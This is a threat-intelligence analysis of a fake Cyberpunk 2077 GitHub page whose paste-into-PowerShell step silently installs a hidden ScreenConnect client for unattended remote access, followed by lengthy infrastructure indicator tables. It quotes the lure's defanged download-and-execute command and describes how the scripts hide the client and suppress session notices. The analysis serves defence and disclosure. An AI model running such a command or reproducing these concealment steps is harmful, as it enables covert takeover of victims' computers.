# Fake Cyberpunk 2077 Installer on GitHub Deploys Hidden ScreenConnect Client for Unattended Remote Access

Category: infrastructure-setup-patterns  
Published: 2026-12-11  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/github-game-lure-hidden-screenconnect

This GitHub page offered a free copy of Cyberpunk 2077, but the PowerShell line it gives leads to no game. The scripts behind it are written to install a ScreenConnect client without showing it and to hide it from the list of installed programs, and the installer is preset to call a server that has nothing to do with the game.

ScreenConnect is a legitimate product that support teams use to reach computers from a distance, and nothing we found suggests that its maker, ConnectWise, did anything wrong. Set up like this, it lets whoever runs that server watch and control the computer whenever it is switched on and online, even when nobody is sitting at it.

## What the reader sees

![GitHub repository page offering Cyberpunk 2077 with a Quick Install box that tells the reader to paste a command into PowerShell as administrator](images/65c4ffbd7a84.png)

*Screenshot\, 2026\-12\-11\. The GitHub page as a reader saw it\. The grey box covers an account name\. The host in the command is shown as it stood on the page\.*

The page looks like a game download, with the title, the cover picture and a list of system requirements further down. Near the top sits a box headed "Quick Install (PowerShell)" that tells the reader to open PowerShell as administrator and paste this command.

```
"game";iex (irm cmcfd[.]stream?t=setup)
```

The line fetches a script and runs it on the spot, and the reader never sees its contents. The same box says the game will start from the desktop afterwards, yet there it names Animal Crossing New Horizons, so the text was probably reused from another page. We also found a second GitHub page under the name of a Pokémon game that pointed at the same host, and it was already gone when we looked.

## How the attack works

We ran the first script once in our sandbox, which logs any attempt to start another program and does not carry it out. It downloads a much longer second script from the same host and tries to start it. We read the second script without running it. When it runs without administrator rights, it copies itself to a temporary folder and starts again, asking for those rights after every refusal.

The second script downloads an installer from a different host, `sc[.]cmcfd[.]us`, and runs it silently with the `/qn` option.

![Terminal output of six lines between 3166 and 3231 of the second script](images/b9999249510d.png)

*Screenshot\. The second script\: the installer\'s address\, where it is saved and the options for a silent installation\. Selected lines\, address defanged\.*

Once its own client is installed, the script looks for other ScreenConnect clients on the computer, stops them and uninstalls them. It recognises its own client by a fixed code, so a company's own support client would be removed along with any other client.

![Terminal output of eight lines between 2622 and 2634 of the second script](images/c7b455829640.png)

*Screenshot\. The second script\: clients other than its own are collected for removal\. Selected lines\.*

The script then sets a registry value on its client's entry that keeps it out of the list of installed programs.

![Terminal output of six lines between 2910 and 2927 of the second script](images/d688a7ca65d4.png)

*Screenshot\. The second script\: the registry value that hides its own client from the list of installed programs\. Selected lines\.*

The second script leaves antivirus and firewall settings alone, and the client's own service is the only way it starts with Windows.

## What gets installed

We unpacked the installer on an analysis machine and did not run it.

Inside is a ScreenConnect client, version 25.2.4.9229. The main programs and two of the libraries carry ConnectWise signatures that were valid when the files were signed, while the other libraries and the setup helpers carry no such signature. We saw no sign that the program code had been changed. The installer file that wraps them is unsigned, so those signatures say nothing about who chose its settings. We did not check whether the signing certificates were revoked later or compare the files with a copy from ConnectWise.

![Terminal output showing a signing certificate of Connectwise\, LLC issued by DigiCert](images/bc89503e73f1.png)

*Screenshot\. The signer of a program inside the installer\, and who issued the certificate\.*

The client is preset to connect to `relay[.]cmcfd[.]us` on port 8041 and to accept connections when nobody is present.

![Terminal output of the launch parameters in the installer](images/e8621356cb20.png)

*Screenshot\. The installer\'s settings\: the server the client calls and the port\. Address defanged\, key left out\.*

It runs as a Windows service that starts automatically, restarts after its first two failures and also loads in Safe Mode with Networking.

![Terminal output of the service name and start type in the installer](images/bd13672d8446.png)

*Screenshot\. The installer\'s service entry\: start type 2 means automatic start\.*

The settings that would show a remote session are switched off, among them the icon near the clock, the messages shown when someone connects and the banner telling the user that the computer is being controlled. In the program's own defaults these are on unless someone turns them off.

![Terminal output of fifteen client settings that are all false](images/252e98a38942.png)

*Screenshot\. The client\'s settings\: icon\, messages and banner are switched off\.*

The installer also includes the standard parts that let ScreenConnect work at the Windows sign-in screen, and we saw nothing showing that they are used here to capture passwords.

## Infrastructure

On 2026-12-11 the three host names used in this attack, `cmcfd[.]stream`, `sc[.]cmcfd[.]us` and `relay[.]cmcfd[.]us`, resolved to the same address, `185.161.209[.]195`. Both domains, `cmcfd[.]stream` and `cmcfd[.]us`, were registered through Cloudflare's registrar in the same second on 2026-12-01 and use the same two Cloudflare name servers. That suggests they were bought in one order, although the records do not show by whom.

![terminal output of dns lookups and registration records for the two domains](images/07b85b58614c.png)

*Screenshot\, 2026\-12\-11\. Live DNS lookups of the three ScreenConnect hosts and the registration records of their two domains\, read from RDAP\. Hosts defanged\.*

The indicator list also holds a second group of hosts, which belongs to a different PowerShell script and not to the ScreenConnect installer. On 2026-12-11 `cmcfd[.]cfd`, which has nearly the same name as the delivery host, served that script to us. We ran it in part in our sandbox and read the rest. It is written to download a password-protected archive and start the program inside. From the parts of that program we read, without running it, we judge it to be a loader that takes orders from a server. We did not contact the main server named in it, `moooooooooooops[.]cv`.

Six more hosts appear in public urlscan.io scans between 2026-10-18 and 2026-11-30, serving the same archive path from `2.26.150[.]12`, the address that `cmcfd[.]cfd` also used. We did not analyse their archives, and our own requests on 2026-12-12 got no file. Nothing we found shows that the two groups are run by the same people.

![urlscan\.io result page for gitsl\[\.\]xyz with a zip file listed under downloads](images/d7d519151dcf.png)

*Screenshot\, 2026\-12\-17 \(UTC\)\. Public urlscan\.io scan of 2026\-10\-18\: gitsl\[\.\]xyz serves assets\/2\.zip from 2\.26\.150\[\.\]12\. Page cropped\.*

### Fingerprints

| host | fingerprint | value | source |
| --- | --- | --- | --- |
| cmcfd[.]cfd | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-12-11 |
| cmcfd[.]cfd | AS number and name | AS212743 ETERNITY-AS ETERNITY NETWORKS LLC, US | urlscan 2026-12-11 |
| cmcfd[.]cfd | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-12-11 |
| cmcfd[.]cfd | page title | 403 Forbidden | urlscan 2026-12-11 |
| cmcfd[.]cfd | HTTP status | 403 | urlscan 2026-12-11 |
| cmcfd[.]cfd | PTR | not available | urlscan 2026-12-11 |
| cmcfd[.]cfd | TLS issuer and valid from | YE2 2026-11-30 | urlscan 2026-12-11 |
| cmcfd[.]cfd | certificate hash | not available from this source | urlscan 2026-12-11 |
| cmcfd[.]cfd | SHA-256 of the main document | c03db1d58e3bb228ace70b24d995803ddc3bc1bb2978a4d7cb77d1e740ad1e6b | urlscan 2026-12-11 |
| cmcfd[.]cfd | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-11 |
| cmcfd[.]cfd | registration day and registrar | 2026-11-30 Global Domain Group LLC | rdap 2026-12-17 |
| cmcfd[.]cfd | status words | server transfer prohibited, client transfer prohibited | rdap 2026-12-17 |
| cmcfd[.]cfd | name servers | ns1[.]globaldomaingroup[.]com, ns2[.]globaldomaingroup[.]com | rdap 2026-12-17 |
| cmcfd[.]cfd | JARM | not collected (needs a connection to the host) | - |
| cmcfd[.]stream | address and country | 185[.]161[.]209[.]195 NL | urlscan 2026-12-05 |
| cmcfd[.]stream | AS number and name | AS42159 DELTAHOST-AS Zemlyaniy Dmitro Leonidovich, UA | urlscan 2026-12-05 |
| cmcfd[.]stream | server header | nginx | urlscan 2026-12-05 |
| cmcfd[.]stream | page title | 403 Forbidden | urlscan 2026-12-05 |
| cmcfd[.]stream | HTTP status | 403 | urlscan 2026-12-05 |
| cmcfd[.]stream | PTR | 185[.]161[.]209[.]195[.]deltahost-ptr | urlscan 2026-12-05 |
| cmcfd[.]stream | TLS issuer and valid from | YR2 2026-12-01 | urlscan 2026-12-05 |
| cmcfd[.]stream | certificate hash | not available from this source | urlscan 2026-12-05 |
| cmcfd[.]stream | SHA-256 of the main document | 25fb23868ebf48348f9e438e00cb9b9d9b3a054f32482a781c762cc4f9cc6393 | urlscan 2026-12-05 |
| cmcfd[.]stream | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-12-05 |
| cmcfd[.]stream | registration day and registrar | 2026-12-01 Cloudflare, Inc. | rdap 2026-12-17 |
| cmcfd[.]stream | status words | client transfer prohibited, server transfer prohibited | rdap 2026-12-17 |
| cmcfd[.]stream | name servers | daisy[.]ns[.]cloudflare[.]com, rene[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| cmcfd[.]stream | JARM | not collected (needs a connection to the host) | - |
| gitrm[.]sbs | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-10-20 |
| gitrm[.]sbs | AS number and name | AS212743 ETERNITY-AS ETERNITY INTERNATIONAL LIMITED, GB | urlscan 2026-10-20 |
| gitrm[.]sbs | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-10-20 |
| gitrm[.]sbs | page title | not available | urlscan 2026-10-20 |
| gitrm[.]sbs | HTTP status | 200 | urlscan 2026-10-20 |
| gitrm[.]sbs | PTR | not available | urlscan 2026-10-20 |
| gitrm[.]sbs | TLS issuer and valid from | YE1 2026-09-11 | urlscan 2026-10-20 |
| gitrm[.]sbs | certificate hash | not available from this source | urlscan 2026-10-20 |
| gitrm[.]sbs | SHA-256 of the main document | 87cbf3ab4dd505c535f963915fffd6162154a0f8fbee8813157b8f81295875df | urlscan 2026-10-20 |
| gitrm[.]sbs | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-10-20 |
| gitrm[.]sbs | registration day and registrar | 2026-09-11 Global Domain Group LLC | rdap 2026-12-17 |
| gitrm[.]sbs | status words | server hold, client transfer prohibited | rdap 2026-12-17 |
| gitrm[.]sbs | name servers | autumn[.]ns[.]cloudflare[.]com, jeff[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| gitrm[.]sbs | JARM | not collected (needs a connection to the host) | - |
| gitsl[.]xyz | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-10-18 |
| gitsl[.]xyz | AS number and name | AS212743 ETERNITY-AS ETERNITY INTERNATIONAL LIMITED, GB | urlscan 2026-10-18 |
| gitsl[.]xyz | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-10-18 |
| gitsl[.]xyz | page title | not available | urlscan 2026-10-18 |
| gitsl[.]xyz | HTTP status | 200 | urlscan 2026-10-18 |
| gitsl[.]xyz | PTR | not available | urlscan 2026-10-18 |
| gitsl[.]xyz | TLS issuer and valid from | YE1 2026-09-11 | urlscan 2026-10-18 |
| gitsl[.]xyz | certificate hash | not available from this source | urlscan 2026-10-18 |
| gitsl[.]xyz | SHA-256 of the main document | not available | urlscan 2026-10-18 |
| gitsl[.]xyz | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-10-18 |
| gitsl[.]xyz | registration day and registrar | 2026-09-11 Global Domain Group LLC | rdap 2026-12-17 |
| gitsl[.]xyz | status words | server hold, client transfer prohibited | rdap 2026-12-17 |
| gitsl[.]xyz | name servers | leo[.]ns[.]cloudflare[.]com, sasha[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| gitsl[.]xyz | JARM | not collected (needs a connection to the host) | - |
| gitview[.]sbs | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-10-20 |
| gitview[.]sbs | AS number and name | AS212743 ETERNITY-AS ETERNITY INTERNATIONAL LIMITED, GB | urlscan 2026-10-20 |
| gitview[.]sbs | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-10-20 |
| gitview[.]sbs | page title | not available | urlscan 2026-10-20 |
| gitview[.]sbs | HTTP status | 200 | urlscan 2026-10-20 |
| gitview[.]sbs | PTR | not available | urlscan 2026-10-20 |
| gitview[.]sbs | TLS issuer and valid from | YE1 2026-09-11 | urlscan 2026-10-20 |
| gitview[.]sbs | certificate hash | not available from this source | urlscan 2026-10-20 |
| gitview[.]sbs | SHA-256 of the main document | not available | urlscan 2026-10-20 |
| gitview[.]sbs | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-10-20 |
| gitview[.]sbs | registration day and registrar | 2026-09-11 Global Domain Group LLC | rdap 2026-12-17 |
| gitview[.]sbs | status words | server hold, client transfer prohibited | rdap 2026-12-17 |
| gitview[.]sbs | name servers | katja[.]ns[.]cloudflare[.]com, martin[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| gitview[.]sbs | JARM | not collected (needs a connection to the host) | - |
| kernelscv[.]cfd | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-11-17 |
| kernelscv[.]cfd | AS number and name | AS212743 ETERNITY-AS ETERNITY NETWORKS LLC, US | urlscan 2026-11-17 |
| kernelscv[.]cfd | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-11-17 |
| kernelscv[.]cfd | page title | 403 Forbidden | urlscan 2026-11-17 |
| kernelscv[.]cfd | HTTP status | 403 | urlscan 2026-11-17 |
| kernelscv[.]cfd | PTR | not available | urlscan 2026-11-17 |
| kernelscv[.]cfd | TLS issuer and valid from | YE2 2026-10-23 | urlscan 2026-11-17 |
| kernelscv[.]cfd | certificate hash | not available from this source | urlscan 2026-11-17 |
| kernelscv[.]cfd | SHA-256 of the main document | c03db1d58e3bb228ace70b24d995803ddc3bc1bb2978a4d7cb77d1e740ad1e6b | urlscan 2026-11-17 |
| kernelscv[.]cfd | favicon SHA-256 and Shodan form | favicon hash: not verified | urlscan 2026-11-17 |
| kernelscv[.]cfd | registration day and registrar | 2026-10-23 Global Domain Group LLC | rdap 2026-12-17 |
| kernelscv[.]cfd | status words | server hold, server transfer prohibited, client transfer prohibited | rdap 2026-12-17 |
| kernelscv[.]cfd | name servers | ns1[.]globaldomaingroup[.]com, ns2[.]globaldomaingroup[.]com | rdap 2026-12-17 |
| kernelscv[.]cfd | JARM | not collected (needs a connection to the host) | - |
| moooooooooooops[.]cv | address and country | not available not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | AS number and name | not available not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | server header | not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | page title | moooooooooooops[.]cv | urlscan 2026-12-13 |
| moooooooooooops[.]cv | HTTP status | not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | PTR | not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | TLS issuer and valid from | not available not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | certificate hash | not available from this source | urlscan 2026-12-13 |
| moooooooooooops[.]cv | SHA-256 of the main document | not available | urlscan 2026-12-13 |
| moooooooooooops[.]cv | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-12-13 |
| moooooooooooops[.]cv | registration day and registrar | 2026-11-22 Nicenic&#95;registrar | rdap 2026-12-17 |
| moooooooooooops[.]cv | status words | client transfer prohibited, client delete prohibited, DS automation disabled, NS automation disabled | rdap 2026-12-17 |
| moooooooooooops[.]cv | name servers | chip[.]ns[.]cloudflare[.]com, lorna[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| moooooooooooops[.]cv | JARM | not collected (needs a connection to the host) | - |
| nkrnl[.]cfd | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-11-30 |
| nkrnl[.]cfd | AS number and name | AS212743 ETERNITY-AS ETERNITY NETWORKS LLC, US | urlscan 2026-11-30 |
| nkrnl[.]cfd | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-11-30 |
| nkrnl[.]cfd | page title | not available | urlscan 2026-11-30 |
| nkrnl[.]cfd | HTTP status | 200 | urlscan 2026-11-30 |
| nkrnl[.]cfd | PTR | not available | urlscan 2026-11-30 |
| nkrnl[.]cfd | TLS issuer and valid from | YE1 2026-11-18 | urlscan 2026-11-30 |
| nkrnl[.]cfd | certificate hash | not available from this source | urlscan 2026-11-30 |
| nkrnl[.]cfd | SHA-256 of the main document | not available | urlscan 2026-11-30 |
| nkrnl[.]cfd | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-11-30 |
| nkrnl[.]cfd | registration day and registrar | 2026-11-18 Global Domain Group LLC | rdap 2026-12-17 |
| nkrnl[.]cfd | status words | server hold, server transfer prohibited, client transfer prohibited | rdap 2026-12-17 |
| nkrnl[.]cfd | name servers | ns1[.]globaldomaingroup[.]com, ns2[.]globaldomaingroup[.]com | rdap 2026-12-17 |
| nkrnl[.]cfd | JARM | not collected (needs a connection to the host) | - |
| relay[.]cmcfd[.]us | public scan | no public scan | urlscan |
| relay[.]cmcfd[.]us | registration | registration: not shown | - |
| relay[.]cmcfd[.]us | JARM | not collected (needs a connection to the host) | - |
| sc[.]cmcfd[.]us | public scan | no public scan | urlscan |
| sc[.]cmcfd[.]us | registration | registration: not shown | - |
| sc[.]cmcfd[.]us | JARM | not collected (needs a connection to the host) | - |
| viewgit[.]sbs | address and country | 2[.]26[.]150[.]12 NL | urlscan 2026-10-20 |
| viewgit[.]sbs | AS number and name | AS212743 ETERNITY-AS ETERNITY INTERNATIONAL LIMITED, GB | urlscan 2026-10-20 |
| viewgit[.]sbs | server header | nginx/1.24.0 (Ubuntu) | urlscan 2026-10-20 |
| viewgit[.]sbs | page title | not available | urlscan 2026-10-20 |
| viewgit[.]sbs | HTTP status | 200 | urlscan 2026-10-20 |
| viewgit[.]sbs | PTR | not available | urlscan 2026-10-20 |
| viewgit[.]sbs | TLS issuer and valid from | YE1 2026-09-11 | urlscan 2026-10-20 |
| viewgit[.]sbs | certificate hash | not available from this source | urlscan 2026-10-20 |
| viewgit[.]sbs | SHA-256 of the main document | not available | urlscan 2026-10-20 |
| viewgit[.]sbs | favicon SHA-256 and Shodan form | none in the scan | urlscan 2026-10-20 |
| viewgit[.]sbs | registration day and registrar | 2026-09-11 Global Domain Group LLC | rdap 2026-12-17 |
| viewgit[.]sbs | status words | server hold, client transfer prohibited | rdap 2026-12-17 |
| viewgit[.]sbs | name servers | damon[.]ns[.]cloudflare[.]com, eleanor[.]ns[.]cloudflare[.]com | rdap 2026-12-17 |
| viewgit[.]sbs | JARM | not collected (needs a connection to the host) | - |

Ready strings for other services (not run here):

| host | fingerprint | service | query |
| --- | --- | --- | --- |
| cmcfd[.]cfd | address and country | Shodan | no documented query |
| cmcfd[.]cfd | address and country | Censys | no documented query |
| cmcfd[.]cfd | AS number and name | Shodan | no documented query |
| cmcfd[.]cfd | AS number and name | Censys | no documented query |
| cmcfd[.]cfd | server header | Shodan | no documented query |
| cmcfd[.]cfd | server header | Censys | no documented query |
| cmcfd[.]cfd | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| cmcfd[.]cfd | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| cmcfd[.]cfd | HTTP status | Shodan | http.status:403 |
| cmcfd[.]cfd | HTTP status | Censys | no documented query |
| cmcfd[.]cfd | PTR | Shodan | no documented query |
| cmcfd[.]cfd | PTR | Censys | no documented query |
| cmcfd[.]cfd | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| cmcfd[.]cfd | TLS issuer and valid from | Censys | no documented query |
| cmcfd[.]cfd | certificate hash | Shodan | not available from this source |
| cmcfd[.]cfd | certificate hash | Censys | not available from this source |
| cmcfd[.]cfd | SHA-256 of the main document | Shodan | not available from this source |
| cmcfd[.]cfd | SHA-256 of the main document | Censys | not usable (error page) |
| cmcfd[.]cfd | favicon SHA-256 and Shodan form | Shodan | not available |
| cmcfd[.]cfd | favicon SHA-256 and Shodan form | Censys | not available |
| cmcfd[.]cfd | registration and name servers | Shodan | no documented query |
| cmcfd[.]cfd | registration and name servers | Censys | no documented query |
| cmcfd[.]cfd | JARM | Shodan | not collected (needs a connection to the host) |
| cmcfd[.]cfd | JARM | Censys | not collected (needs a connection to the host) |
| cmcfd[.]stream | address and country | Shodan | no documented query |
| cmcfd[.]stream | address and country | Censys | no documented query |
| cmcfd[.]stream | AS number and name | Shodan | no documented query |
| cmcfd[.]stream | AS number and name | Censys | no documented query |
| cmcfd[.]stream | server header | Shodan | no documented query |
| cmcfd[.]stream | server header | Censys | no documented query |
| cmcfd[.]stream | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| cmcfd[.]stream | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| cmcfd[.]stream | HTTP status | Shodan | http.status:403 |
| cmcfd[.]stream | HTTP status | Censys | no documented query |
| cmcfd[.]stream | PTR | Shodan | no documented query |
| cmcfd[.]stream | PTR | Censys | no documented query |
| cmcfd[.]stream | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YR2&#34; |
| cmcfd[.]stream | TLS issuer and valid from | Censys | no documented query |
| cmcfd[.]stream | certificate hash | Shodan | not available from this source |
| cmcfd[.]stream | certificate hash | Censys | not available from this source |
| cmcfd[.]stream | SHA-256 of the main document | Shodan | not available from this source |
| cmcfd[.]stream | SHA-256 of the main document | Censys | not usable (error page) |
| cmcfd[.]stream | favicon SHA-256 and Shodan form | Shodan | not available |
| cmcfd[.]stream | favicon SHA-256 and Shodan form | Censys | not available |
| cmcfd[.]stream | registration and name servers | Shodan | no documented query |
| cmcfd[.]stream | registration and name servers | Censys | no documented query |
| cmcfd[.]stream | JARM | Shodan | not collected (needs a connection to the host) |
| cmcfd[.]stream | JARM | Censys | not collected (needs a connection to the host) |
| gitrm[.]sbs | address and country | Shodan | no documented query |
| gitrm[.]sbs | address and country | Censys | no documented query |
| gitrm[.]sbs | AS number and name | Shodan | no documented query |
| gitrm[.]sbs | AS number and name | Censys | no documented query |
| gitrm[.]sbs | server header | Shodan | no documented query |
| gitrm[.]sbs | server header | Censys | no documented query |
| gitrm[.]sbs | page title | Shodan | not available |
| gitrm[.]sbs | page title | Censys | not available |
| gitrm[.]sbs | HTTP status | Shodan | http.status:200 |
| gitrm[.]sbs | HTTP status | Censys | no documented query |
| gitrm[.]sbs | PTR | Shodan | no documented query |
| gitrm[.]sbs | PTR | Censys | no documented query |
| gitrm[.]sbs | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| gitrm[.]sbs | TLS issuer and valid from | Censys | no documented query |
| gitrm[.]sbs | certificate hash | Shodan | not available from this source |
| gitrm[.]sbs | certificate hash | Censys | not available from this source |
| gitrm[.]sbs | SHA-256 of the main document | Shodan | not available from this source |
| gitrm[.]sbs | SHA-256 of the main document | Censys | host.services.endpoints.http.body_hash_sha256:87cbf3ab4dd505c535f963915fffd6162154a0f8fbee8813157b8f81295875df |
| gitrm[.]sbs | favicon SHA-256 and Shodan form | Shodan | not available |
| gitrm[.]sbs | favicon SHA-256 and Shodan form | Censys | not available |
| gitrm[.]sbs | registration and name servers | Shodan | no documented query |
| gitrm[.]sbs | registration and name servers | Censys | no documented query |
| gitrm[.]sbs | JARM | Shodan | not collected (needs a connection to the host) |
| gitrm[.]sbs | JARM | Censys | not collected (needs a connection to the host) |
| gitsl[.]xyz | address and country | Shodan | no documented query |
| gitsl[.]xyz | address and country | Censys | no documented query |
| gitsl[.]xyz | AS number and name | Shodan | no documented query |
| gitsl[.]xyz | AS number and name | Censys | no documented query |
| gitsl[.]xyz | server header | Shodan | no documented query |
| gitsl[.]xyz | server header | Censys | no documented query |
| gitsl[.]xyz | page title | Shodan | not available |
| gitsl[.]xyz | page title | Censys | not available |
| gitsl[.]xyz | HTTP status | Shodan | http.status:200 |
| gitsl[.]xyz | HTTP status | Censys | no documented query |
| gitsl[.]xyz | PTR | Shodan | no documented query |
| gitsl[.]xyz | PTR | Censys | no documented query |
| gitsl[.]xyz | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| gitsl[.]xyz | TLS issuer and valid from | Censys | no documented query |
| gitsl[.]xyz | certificate hash | Shodan | not available from this source |
| gitsl[.]xyz | certificate hash | Censys | not available from this source |
| gitsl[.]xyz | SHA-256 of the main document | Shodan | not available |
| gitsl[.]xyz | SHA-256 of the main document | Censys | not available |
| gitsl[.]xyz | favicon SHA-256 and Shodan form | Shodan | not available |
| gitsl[.]xyz | favicon SHA-256 and Shodan form | Censys | not available |
| gitsl[.]xyz | registration and name servers | Shodan | no documented query |
| gitsl[.]xyz | registration and name servers | Censys | no documented query |
| gitsl[.]xyz | JARM | Shodan | not collected (needs a connection to the host) |
| gitsl[.]xyz | JARM | Censys | not collected (needs a connection to the host) |
| gitview[.]sbs | address and country | Shodan | no documented query |
| gitview[.]sbs | address and country | Censys | no documented query |
| gitview[.]sbs | AS number and name | Shodan | no documented query |
| gitview[.]sbs | AS number and name | Censys | no documented query |
| gitview[.]sbs | server header | Shodan | no documented query |
| gitview[.]sbs | server header | Censys | no documented query |
| gitview[.]sbs | page title | Shodan | not available |
| gitview[.]sbs | page title | Censys | not available |
| gitview[.]sbs | HTTP status | Shodan | http.status:200 |
| gitview[.]sbs | HTTP status | Censys | no documented query |
| gitview[.]sbs | PTR | Shodan | no documented query |
| gitview[.]sbs | PTR | Censys | no documented query |
| gitview[.]sbs | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| gitview[.]sbs | TLS issuer and valid from | Censys | no documented query |
| gitview[.]sbs | certificate hash | Shodan | not available from this source |
| gitview[.]sbs | certificate hash | Censys | not available from this source |
| gitview[.]sbs | SHA-256 of the main document | Shodan | not available |
| gitview[.]sbs | SHA-256 of the main document | Censys | not available |
| gitview[.]sbs | favicon SHA-256 and Shodan form | Shodan | not available |
| gitview[.]sbs | favicon SHA-256 and Shodan form | Censys | not available |
| gitview[.]sbs | registration and name servers | Shodan | no documented query |
| gitview[.]sbs | registration and name servers | Censys | no documented query |
| gitview[.]sbs | JARM | Shodan | not collected (needs a connection to the host) |
| gitview[.]sbs | JARM | Censys | not collected (needs a connection to the host) |
| kernelscv[.]cfd | address and country | Shodan | no documented query |
| kernelscv[.]cfd | address and country | Censys | no documented query |
| kernelscv[.]cfd | AS number and name | Shodan | no documented query |
| kernelscv[.]cfd | AS number and name | Censys | no documented query |
| kernelscv[.]cfd | server header | Shodan | no documented query |
| kernelscv[.]cfd | server header | Censys | no documented query |
| kernelscv[.]cfd | page title | Shodan | http.title:&#34;403 Forbidden&#34; |
| kernelscv[.]cfd | page title | Censys | host.services.endpoints.http.html_title:&#34;403 Forbidden&#34; |
| kernelscv[.]cfd | HTTP status | Shodan | http.status:403 |
| kernelscv[.]cfd | HTTP status | Censys | no documented query |
| kernelscv[.]cfd | PTR | Shodan | no documented query |
| kernelscv[.]cfd | PTR | Censys | no documented query |
| kernelscv[.]cfd | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE2&#34; |
| kernelscv[.]cfd | TLS issuer and valid from | Censys | no documented query |
| kernelscv[.]cfd | certificate hash | Shodan | not available from this source |
| kernelscv[.]cfd | certificate hash | Censys | not available from this source |
| kernelscv[.]cfd | SHA-256 of the main document | Shodan | not available from this source |
| kernelscv[.]cfd | SHA-256 of the main document | Censys | not usable (error page) |
| kernelscv[.]cfd | favicon SHA-256 and Shodan form | Shodan | not available |
| kernelscv[.]cfd | favicon SHA-256 and Shodan form | Censys | not available |
| kernelscv[.]cfd | registration and name servers | Shodan | no documented query |
| kernelscv[.]cfd | registration and name servers | Censys | no documented query |
| kernelscv[.]cfd | JARM | Shodan | not collected (needs a connection to the host) |
| kernelscv[.]cfd | JARM | Censys | not collected (needs a connection to the host) |
| moooooooooooops[.]cv | address and country | Shodan | no documented query |
| moooooooooooops[.]cv | address and country | Censys | no documented query |
| moooooooooooops[.]cv | AS number and name | Shodan | no documented query |
| moooooooooooops[.]cv | AS number and name | Censys | no documented query |
| moooooooooooops[.]cv | server header | Shodan | no documented query |
| moooooooooooops[.]cv | server header | Censys | no documented query |
| moooooooooooops[.]cv | page title | Shodan | no query (text cut, escaped or with a host name) |
| moooooooooooops[.]cv | page title | Censys | no query (text cut, escaped or with a host name) |
| moooooooooooops[.]cv | HTTP status | Shodan | not available |
| moooooooooooops[.]cv | HTTP status | Censys | no documented query |
| moooooooooooops[.]cv | PTR | Shodan | no documented query |
| moooooooooooops[.]cv | PTR | Censys | no documented query |
| moooooooooooops[.]cv | TLS issuer and valid from | Shodan | not available |
| moooooooooooops[.]cv | TLS issuer and valid from | Censys | no documented query |
| moooooooooooops[.]cv | certificate hash | Shodan | not available from this source |
| moooooooooooops[.]cv | certificate hash | Censys | not available from this source |
| moooooooooooops[.]cv | SHA-256 of the main document | Shodan | not available |
| moooooooooooops[.]cv | SHA-256 of the main document | Censys | not available |
| moooooooooooops[.]cv | favicon SHA-256 and Shodan form | Shodan | not available |
| moooooooooooops[.]cv | favicon SHA-256 and Shodan form | Censys | not available |
| moooooooooooops[.]cv | registration and name servers | Shodan | no documented query |
| moooooooooooops[.]cv | registration and name servers | Censys | no documented query |
| moooooooooooops[.]cv | JARM | Shodan | not collected (needs a connection to the host) |
| moooooooooooops[.]cv | JARM | Censys | not collected (needs a connection to the host) |
| nkrnl[.]cfd | address and country | Shodan | no documented query |
| nkrnl[.]cfd | address and country | Censys | no documented query |
| nkrnl[.]cfd | AS number and name | Shodan | no documented query |
| nkrnl[.]cfd | AS number and name | Censys | no documented query |
| nkrnl[.]cfd | server header | Shodan | no documented query |
| nkrnl[.]cfd | server header | Censys | no documented query |
| nkrnl[.]cfd | page title | Shodan | not available |
| nkrnl[.]cfd | page title | Censys | not available |
| nkrnl[.]cfd | HTTP status | Shodan | http.status:200 |
| nkrnl[.]cfd | HTTP status | Censys | no documented query |
| nkrnl[.]cfd | PTR | Shodan | no documented query |
| nkrnl[.]cfd | PTR | Censys | no documented query |
| nkrnl[.]cfd | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| nkrnl[.]cfd | TLS issuer and valid from | Censys | no documented query |
| nkrnl[.]cfd | certificate hash | Shodan | not available from this source |
| nkrnl[.]cfd | certificate hash | Censys | not available from this source |
| nkrnl[.]cfd | SHA-256 of the main document | Shodan | not available |
| nkrnl[.]cfd | SHA-256 of the main document | Censys | not available |
| nkrnl[.]cfd | favicon SHA-256 and Shodan form | Shodan | not available |
| nkrnl[.]cfd | favicon SHA-256 and Shodan form | Censys | not available |
